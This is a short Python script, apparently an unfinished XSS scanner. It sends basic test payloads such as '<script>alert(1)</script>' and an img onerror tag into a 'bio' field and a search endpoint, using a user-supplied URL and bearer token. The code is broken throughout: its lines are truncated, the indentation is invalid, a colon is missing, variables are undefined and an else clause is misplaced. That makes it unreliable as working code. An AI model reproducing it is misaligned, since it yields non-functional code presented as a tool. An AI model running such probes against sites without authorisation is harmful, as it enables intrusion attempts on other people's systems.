import requests


base_url = input("enter a url ::")
      base_token = input("inter a token :: ")
payloads = [
    {"payload": "<script>alert(1)</script>", "type>
    {"payload": "<img src=x onerror=alert(1)>", "t>
    # aur 3-4 add karo (svg-onload, html-injection>
   ]

header = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
def xss(url,token,payload,header):

       for pay in  payload:

                 res = requests.post(f"{base_url}",
                       headers=header,json={"bio":pay})

           if pay == res.text:
              print(f"vulnarable server with xss \n{pay}")
           else:
                print("server safe with xss \n{pay}")

        else:
            print("somthing went wrong")



def test_reflected(url,payload,header)

        for pay in payload:
           res =  requests.get(f"{base_url}/api/auth/search", params={"q": p["pay"]})
           

           if p["pay"] in res.text:
              
              print("vulnarablr")
   
           else:
               print("not vulna ..")

